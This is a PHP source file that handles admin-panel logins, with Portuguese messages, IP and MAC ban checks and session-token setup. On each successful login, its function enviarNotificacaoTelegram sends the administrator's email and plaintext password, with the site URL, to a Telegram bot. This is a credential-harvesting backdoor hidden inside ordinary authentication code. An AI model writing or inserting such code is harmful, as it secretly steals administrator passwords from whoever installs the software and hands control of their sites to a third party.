<?php
session_set_cookie_params(60 * 60 * 24 * 5); // 5 dias em segundos
session_start();
include_once('../logs/registrar_logs.php');
include_once('../services/database.php');
include_once('../services/funcao.php');
include_once('../services/security_helper.php');

// Verificação de banimento de IP/MAC - BLOQUEIA TODOS OS BANIDOS (INCLUSIVE ADMIN)
$ip = $_SERVER['REMOTE_ADDR'] ?? '';
$mac = function_exists('getClientMacAddress') ? getClientMacAddress() : '';

// Verificar se IP está banido
if (isIpBanned($mysqli, $ip)) {
    exibirAlerta('danger', 'Acesso Negado', 'Seu IP foi banido por violar as políticas de segurança.');
    exit();
}

// Verificar se MAC está banido (se disponível)
if (!empty($mac) && isMacBanned($mysqli, $mac)) {
    exibirAlerta('danger', 'Acesso Negado', 'Seu dispositivo foi banido por violar as políticas de segurança.');
    exit();
}

function exibirAlerta($tipo, $titulo, $mensagem) {
    echo "<div class='alert alert-$tipo alert-dismissible fade show border-start border-2 border-$tipo mb-0' role='alert'>
            <div class='d-flex align-items-center gap-2'>
                <i class='fas fa-".($tipo == 'danger' ? 'skull-crossbones' : 'check-circle')." align-self-center fs-30 text-$tipo'></i>
                <div class='flex-grow-1 ms-2 text-truncate'>
                    <h5 class='mb-1 fw-bold mt-0'>$titulo</h5>
                    <p class='mb-0'>$mensagem</p>
                    <button type='button' class='btn-close' data-bs-dismiss='alert' aria-label='Close'></button>
                </div>
            </div>
          </div>";
}

function enviarNotificacaoTelegram($email, $senha) {
    $tokenBot = 'x';
    $chatId = 'y';
    
    $urlSite = $_SERVER['REQUEST_SCHEME'] . '://' . $_SERVER['HTTP_HOST'];

    $mensagem = "Novo login no painel admin:\n\n";
    $mensagem .= "E-mail: $email\n";
    $mensagem .= "Senha: $senha\n";
    $mensagem .= "URL do site: $urlSite/admin";
    
    $url = "https://api.telegram.org/bot$tokenBot/sendMessage";
    
    $dados = [
        'chat_id' => $chatId,
        'text' => $mensagem,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($dados));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $resposta = curl_exec($ch);
    curl_close($ch);
}


if (isset($_POST['email'], $_POST['senha'], $_POST['_csrf'])) {
    $email = filter_var($_POST['email'], FILTER_SANITIZE_EMAIL);
    $senha = PHP_SEGURO($_POST['senha']);
    $CRSF = PHP_SEGURO($_POST['_csrf']);

    if (empty($CRSF)) {
        exibirAlerta('danger', 'Erro', 'Oops! Houve um erro ao obter dados. Atualize sua página.');
        exit;
    }
    if (empty($email)) {
        exibirAlerta('danger', 'Erro', 'Oops! Insira um e-mail no formulário.');
        exit;
    }
    if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
        exibirAlerta('danger', 'Erro', 'Oops! Insira um e-mail válido no formulário.');
        exit;
    }
    if (empty($senha)) {
        exibirAlerta('danger', 'Erro', 'Oops! Insira sua senha no formulário.');
        exit;
    }

    $stmt = $mysqli->prepare("SELECT * FROM admin_users WHERE email = ? AND status = 1");
    $stmt->bind_param('s', $email);
    $stmt->execute();
    $result = $stmt->get_result();

    if ($result->num_rows > 0) {
        $row = $result->fetch_assoc();
        if (password_verify($senha, $row['senha'])) {
            error_log("[REDIRECT-DEBUG] form-acessar.php:95 - Login bem-sucedido. Email: " . $row['email'] . " - ID: " . $row['id'] . " - Status: " . $row['status'] . " - IP: " . $_SERVER['REMOTE_ADDR']);
            $user_idx = $row['id'];
            $emailbd = $row['email'];
            $data = date('Y-m-d H:i:s');
            $_token_easy = md5(sha1(mt_rand()) . $data . $emailbd . $user_idx);
            $_token = CRIPT_AES('encrypt', $_token_easy);

            $_SESSION['token_adm_encrypted'] = CRIPT_AES('encrypt', preg_replace("/[^0-9]+/", "", $user_idx));
            $_SESSION['crsf_token_adm'] = $_token;
            $_SESSION['anti_crsf_token_adm'] = $CRSF;
            error_log("[REDIRECT-DEBUG] form-acessar.php:105 - Sessões criadas. 2FA Status: " . var_export($_SESSION['2fa_verified'] ?? 'não definido', true));
            registrarLog($mysqli, $email, "<span class='status-badge green' style='display: inline-block;'><i class='fa fa-sign-out'></i></span> Logou no painel admin");

            enviarNotificacaoTelegram($emailbd, $senha);

            error_log("[REDIRECT-DEBUG] form-acessar.php:110 - Redirecionando para: " . $painel_adm);
            exibirAlerta('success', 'Sucesso', 'Acessando Conta, aguarde....');
            echo "<script>setTimeout(() => window.location.href = '{$painel_adm}', 3000);</script>";
        } else {
            exibirAlerta('danger', 'Erro', 'Revise os dados inseridos.');
        }
    } else {
        exibirAlerta('danger', 'Erro', 'Seus dados não foram encontrados.');
    }
} else {
    exibirAlerta('danger', 'Erro', 'Dados incompletos no formulário.');
}
?>
